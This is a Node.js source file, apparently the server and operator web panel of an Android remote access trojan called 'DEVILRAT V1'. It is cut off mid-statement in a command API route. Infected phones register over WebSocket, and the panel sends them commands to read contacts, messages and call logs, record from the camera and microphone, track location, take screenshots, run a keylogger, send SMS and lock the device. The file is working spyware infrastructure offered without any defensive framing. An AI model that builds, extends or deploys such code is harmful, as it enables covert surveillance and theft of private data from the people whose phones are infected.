const express = require('express');
const WebSocket = require('ws');
const http = require('http');
const { v4: uuidv4 } = require('uuid');

const app = express();
const server = http.createServer(app);
const wss = new WebSocket.Server({ server });

// DEVILRAT DATABASE
const devices = new Map(); // id -> {info, ws, commands}
const logs = [];

// WEBSOCKET FOR DEVICES
wss.on('connection', (ws, req) => {
  const deviceId = uuidv4();
  const ip = req.socket.remoteAddress;
  
  console.log(`🔥 New connection: ${deviceId} from ${ip}`);
  
  ws.on('message', (message) => {
    try {
      const data = JSON.parse(message);
      
      // DEVICE REGISTRATION
      if (data.type === 'register') {
        const deviceInfo = {
          id: deviceId,
          ws: ws,
          model: data.model || 'Unknown',
          battery: data.battery || '100%',
          android: data.android || 'Unknown',
          version: data.version || 'Unknown',
          ip: ip,
          connected: new Date().toISOString(),
          status: 'online',
          lastSeen: Date.now()
        };
        
        devices.set(deviceId, deviceInfo);
        logs.push({type: 'device_connected', deviceId, time: new Date()});
        
        ws.send(JSON.stringify({
          type: 'registered',
          deviceId: deviceId,
          message: 'DEVILRAT V1 - KEGELAPAN ABADI'
        }));
        
        console.log(`📱 Device registered: ${deviceInfo.model} (${deviceId})`);
        broadcastDevices();
      }
      
      // DEVICE RESPONSE
      if (data.type === 'response') {
        logs.push({
          type: 'device_response',
          deviceId,
          command: data.command,
          result: data.result,
          time: new Date()
        });
        
        // Broadcast to all web clients
        wss.clients.forEach(client => {
          if (client !== ws && client.readyState === WebSocket.OPEN) {
            client.send(JSON.stringify({
              type: 'device_response',
              deviceId,
              command: data.command,
              result: data.result
            }));
          }
        });
      }
      
    } catch (err) {
      console.error('Message error:', err);
    }
  });
  
  ws.on('close', () => {
    const device = devices.get(deviceId);
    if (device) {
      logs.push({type: 'device_disconnected', deviceId, time: new Date()});
      devices.delete(deviceId);
      console.log(`📱 Device disconnected: ${device.model}`);
      broadcastDevices();
    }
  });
});

// BROADCAST DEVICE LIST TO WEB CLIENTS
function broadcastDevices() {
  const deviceList = Array.from(devices.values()).map(d => ({
    id: d.id,
    model: d.model,
    battery: d.battery,
    android: d.android,
    version: d.version,
    ip: d.ip,
    connected: d.connected,
    status: Date.now() - d.lastSeen < 30000 ? 'online' : 'offline'
  }));
  
  const message = JSON.stringify({
    type: 'device_list',
    devices: deviceList,
    count: deviceList.length
  });
  
  wss.clients.forEach(client => {
    if (client.readyState === WebSocket.OPEN) {
      client.send(message);
    }
  });
}

// EXPRESS ROUTES
app.use(express.json());
app.use(express.static('public'));

// SIMPLE WEB PANEL
app.get('/', (req, res) => {
  res.send(`
<!DOCTYPE html>
<html>
<head>
    <title>DEVILRAT V1</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { 
            background: #000; 
            color: #ff0000; 
            font-family: 'Courier New', monospace;
            padding: 20px;
            min-height: 100vh;
        }
        .header {
            text-align: center;
            margin-bottom: 30px;
            padding: 20px;
            border-bottom: 3px solid #8b0000;
        }
        .devil-title {
            font-size: 2.5em;
            text-shadow: 0 0 15px #ff0000;
            margin-bottom: 10px;
        }
        .stats {
            display: grid;
            grid-template-columns: repeat(3, 1fr);
            gap: 15px;
            margin: 20px 0;
        }
        .stat-box {
            background: #111;
            padding: 20px;
            border-radius: 10px;
            border: 1px solid #333;
            text-align: center;
        }
        .stat-value {
            font-size: 2.5em;
            color: #ff0000;
            font-weight: bold;
        }
        .device-list {
            margin-top: 30px;
        }
        .device-card {
            background: #111;
            border-left: 5px solid #8b0000;
            padding: 15px;
            margin: 10px 0;
            border-radius: 5px;
        }
        .device-header {
            display: flex;
            justify-content: space-between;
            margin-bottom: 10px;
        }
        .device-model {
            font-weight: bold;
            font-size: 1.2em;
        }
        .device-status {
            background: #008000;
            color: white;
            padding: 5px 10px;
            border-radius: 15px;
            font-size: 0.8em;
        }
        .device-status.offline {
            background: #8b0000;
        }
        .command-panel {
            position: fixed;
            bottom: 0;
            left: 0;
            right: 0;
            background: rgba(0,0,0,0.9);
            padding: 15px;
            border-top: 2px solid #ff0000;
            display: grid;
            grid-template-columns: repeat(3, 1fr);
            gap: 10px;
        }
        .cmd-btn {
            background: #8b0000;
            color: white;
            border: none;
            padding: 12px;
            border-radius: 8px;
            font-weight: bold;
            cursor: pointer;
        }
        .cmd-btn:active {
            background: #ff0000;
            transform: scale(0.95);
        }
        .logs {
            background: #111;
            padding: 15px;
            border-radius: 10px;
            margin-top: 20px;
            max-height: 200px;
            overflow-y: auto;
            border: 1px solid #333;
        }
        .log-item {
            padding: 5px;
            border-bottom: 1px solid #222;
            font-size: 0.9em;
        }
        .modal {
            display: none;
            position: fixed;
            top: 0;
            left: 0;
            right: 0;
            bottom: 0;
            background: rgba(0,0,0,0.9);
            z-index: 1000;
            padding: 20px;
        }
        .modal-content {
            background: #000;
            border: 2px solid #ff0000;
            padding: 20px;
            border-radius: 10px;
            max-width: 400px;
            margin: 50px auto;
        }
        .input-field {
            width: 100%;
            padding: 10px;
            margin: 10px 0;
            background: #111;
            border: 1px solid #333;
            color: white;
            border-radius: 5px;
        }
        .execute-btn {
            background: #ff0000;
            color: white;
            border: none;
            padding: 15px;
            width: 100%;
            border-radius: 8px;
            font-weight: bold;
            cursor: pointer;
            margin-top: 10px;
        }
    </style>
</head>
<body>
    <div class="header">
        <div class="devil-title">👹 DEVILRAT V1</div>
        <div style="color: #888;">RAILWAY DEPLOYMENT - FULL CONTROL</div>
    </div>
    
    <div class="stats">
        <div class="stat-box">
            <div class="stat-value" id="deviceCount">0</div>
            <div>DEVICES</div>
        </div>
        <div class="stat-box">
            <div class="stat-value" id="onlineCount">0</div>
            <div>ONLINE</div>
        </div>
        <div class="stat-box">
            <div class="stat-value" id="commands">0</div>
            <div>COMMANDS</div>
        </div>
    </div>
    
    <div class="device-list" id="deviceList">
        <!-- Devices will appear here -->
    </div>
    
    <div class="logs" id="logs">
        <div style="color: #ff0000; margin-bottom: 10px;">SYSTEM LOGS:</div>
        <div id="logContent"></div>
    </div>
    
    <div class="command-panel">
        <button class="cmd-btn" onclick="showCommand('sms')">📱 SMS</button>
        <button class="cmd-btn" onclick="showCommand('call')">📞 CALL</button>
        <button class="cmd-btn" onclick="showCommand('location')">📍 LOC</button>
        <button class="cmd-btn" onclick="showCommand('camera')">📸 CAMERA</button>
        <button class="cmd-btn" onclick="showCommand('mic')">🎤 MIC</button>
        <button class="cmd-btn" onclick="showCommand('vibrate')">📳 VIBRATE</button>
        <button class="cmd-btn" onclick="showCommand('toast')">💬 TOAST</button>
        <button class="cmd-btn" onclick="showCommand('file')">📁 FILE</button>
        <button class="cmd-btn" onclick="showCommand('lock')">🔒 LOCK</button>
    </div>
    
    <!-- Command Modal -->
    <div class="modal" id="commandModal">
        <div class="modal-content">
            <div style="display: flex; justify-content: space-between; margin-bottom: 20px;">
                <div style="font-size: 1.3em; color: #ff0000;" id="modalTitle">COMMAND</div>
                <button onclick="closeModal()" style="background: #8b0000; color: white; border: none; width: 30px; height: 30px; border-radius: 50%;">×</button>
            </div>
            <div id="modalBody">
                <select id="deviceSelect" class="input-field">
                    <option value="">Select Device</option>
                </select>
                <div id="commandFields"></div>
                <button class="execute-btn" onclick="executeCommand()">EXECUTE</button>
            </div>
        </div>
    </div>

    <script>
        let ws = null;
        let selectedDevice = null;
        let commandCount = 0;
        
        // Connect WebSocket
        function connect() {
            const protocol = window.location.protocol === 'https:' ? 'wss:' : 'ws:';
            const wsUrl = protocol + '//' + window.location.host;
            
            ws = new WebSocket(wsUrl);
            
            ws.onopen = () => {
                console.log('Connected to DEVILRAT');
                addLog('Connected to server');
            };
            
            ws.onmessage = (event) => {
                const data = JSON.parse(event.data);
                
                switch(data.type) {
                    case 'device_list':
                        updateDeviceList(data.devices);
                        break;
                    
                    case 'device_response':
                        addLog(`Response from device: ${data.command} = ${JSON.stringify(data.result)}`);
                        break;
                    
                    case 'registered':
                        addLog(`Device registered: ${data.deviceId}`);
                        break;
                }
            };
            
            ws.onclose = () => {
                addLog('Disconnected, reconnecting...');
                setTimeout(connect, 3000);
            };
        }
        
        function updateDeviceList(devices) {
            const deviceList = document.getElementById('deviceList');
            const select = document.getElementById('deviceSelect');
            
            deviceList.innerHTML = '';
            select.innerHTML = '<option value="">Select Device</option>';
            
            let onlineCount = 0;
            
            devices.forEach(device => {
                if (device.status === 'online') onlineCount++;
                
                // Device card
                deviceList.innerHTML += \`
                    <div class="device-card" onclick="selectDevice('\${device.id}')">
                        <div class="device-header">
                            <div class="device-model">\${device.model}</div>
                            <div class="device-status \${device.status === 'online' ? '' : 'offline'}">\${device.status.toUpperCase()}</div>
                        </div>
                        <div style="color: #888; font-size: 0.9em;">
                            🔋 \${device.battery} | 📱 \${device.android} | 🌐 \${device.ip}
                        </div>
                    </div>
                \`;
                
                // Dropdown option
                select.innerHTML += \`<option value="\${device.id}">\${device.model} (\${device.status})</option>\`;
            });
            
            document.getElementById('deviceCount').textContent = devices.length;
            document.getElementById('onlineCount').textContent = onlineCount;
        }
        
        function selectDevice(deviceId) {
            selectedDevice = deviceId;
            document.getElementById('deviceSelect').value = deviceId;
            showCommand('quick');
        }
        
        function showCommand(type) {
            const modal = document.getElementById('commandModal');
            const title = document.getElementById('modalTitle');
            const fields = document.getElementById('commandFields');
            
            let html = '';
            
            switch(type) {
                case 'sms':
                    title.textContent = 'SEND SMS';
                    html = \`
                        <input type="text" class="input-field" id="smsNumber" placeholder="Phone Number">
                        <textarea class="input-field" id="smsMessage" placeholder="Message" rows="3"></textarea>
                    \`;
                    break;
                    
                case 'location':
                    title.textContent = 'GET LOCATION';
                    html = \`<div style="text-align: center; padding: 20px;">Will fetch device location</div>\`;
                    break;
                    
                case 'camera':
                    title.textContent = 'CAMERA CONTROL';
                    html = \`
                        <input type="number" class="input-field" id="camDuration" value="10" placeholder="Duration (seconds)">
                        <button class="execute-btn" onclick="sendCommand('camera_main')" style="margin: 5px 0;">FRONT CAMERA</button>
                        <button class="execute-btn" onclick="sendCommand('camera_selfie')" style="margin: 5px 0;">SELFIE CAMERA</button>
                    \`;
                    break;
                    
                case 'mic':
                    title.textContent = 'MICROPHONE';
                    html = \`
                        <input type="number" class="input-field" id="micDuration" value="30" placeholder="Duration (seconds)">
                    \`;
                    break;
                    
                case 'vibrate':
                    title.textContent = 'VIBRATE DEVICE';
                    html = \`
                        <input type="number" class="input-field" id="vibrateDuration" value="1000" placeholder="Duration (ms)">
                    \`;
                    break;
                    
                case 'toast':
                    title.textContent = 'SHOW TOAST';
                    html = \`
                        <input type="text" class="input-field" id="toastMessage" placeholder="Toast message">
                    \`;
                    break;
                    
                case 'quick':
                    title.textContent = 'QUICK COMMANDS';
                    html = \`
                        <div style="display: grid; grid-template-columns: repeat(2, 1fr); gap: 10px;">
                            <button class="execute-btn" onclick="sendCommand('get_contacts')">CONTACTS</button>
                            <button class="execute-btn" onclick="sendCommand('get_messages')">MESSAGES</button>
                            <button class="execute-btn" onclick="sendCommand('get_calls')">CALLS</button>
                            <button class="execute-btn" onclick="sendCommand('get_apps')">APPS</button>
                            <button class="execute-btn" onclick="sendCommand('screenshot')">SCREENSHOT</button>
                            <button class="execute-btn" onclick="sendCommand('keylogger')">KEYLOGGER</button>
                        </div>
                    \`;
                    break;
            }
            
            fields.innerHTML = html;
            modal.style.display = 'block';
        }
        
        function closeModal() {
            document.getElementById('commandModal').style.display = 'none';
        }
        
        function executeCommand() {
            const deviceId = document.getElementById('deviceSelect').value;
            if (!deviceId) {
                alert('Select a device first!');
                return;
            }
            
            selectedDevice = deviceId;
            sendCommand(getCommandType());
        }
        
        function getCommandType() {
            const title = document.getElementById('modalTitle').textContent;
            if (title.includes('SMS')) return 'send_sms';
            if (title.includes('LOCATION')) return 'get_location';
            if (title.includes('CAMERA')) return 'camera';
            if (title.includes('MIC')) return 'microphone';
            if (title.includes('VIBRATE')) return 'vibrate';
            if (title.includes('TOAST')) return 'toast';
            return 'custom';
        }
        
        function sendCommand(command) {
            if (!selectedDevice) {
                alert('Select a device first!');
                return;
            }
            
            const params = {};
            
            if (command === 'send_sms') {
                params.number = document.getElementById('smsNumber')?.value;
                params.message = document.getElementById('smsMessage')?.value;
            } else if (command === 'microphone') {
                params.duration = document.getElementById('micDuration')?.value || 30;
            } else if (command === 'vibrate') {
                params.duration = document.getElementById('vibrateDuration')?.value || 1000;
            } else if (command === 'toast') {
                params.message = document.getElementById('toastMessage')?.value;
            } else if (command.includes('camera')) {
                params.duration = document.getElementById('camDuration')?.value || 10;
            }
            
            if (ws && ws.readyState === WebSocket.OPEN) {
                ws.send(JSON.stringify({
                    type: 'command',
                    deviceId: selectedDevice,
                    command: command,
                    params: params
                }));
                
                commandCount++;
                document.getElementById('commands').textContent = commandCount;
                addLog(\`Command sent to \${selectedDevice}: \${command}\`);
                closeModal();
            } else {
                alert('Not connected to server');
            }
        }
        
        function addLog(message) {
            const logContent = document.getElementById('logContent');
            const time = new Date().toLocaleTimeString();
            logContent.innerHTML = \`<div class="log-item">[\${time}] \${message}</div>\` + logContent.innerHTML;
        }
        
        // Initialize
        connect();
        
        // Close modal on outside click
        window.onclick = function(event) {
            const modal = document.getElementById('commandModal');
            if (event.target === modal) {
                closeModal();
            }
        }
    </script>
</body>
</html>
  `);
});

// COMMAND API
app.post('/api/command', (req, res) => {
  const { deviceId, command, params } = req.body;
  const device = devices.get(deviceId);
  
  if (!device) {
    return res.status(404).json({ error: 'Device not found' });
  }
  
  if (device.ws &&
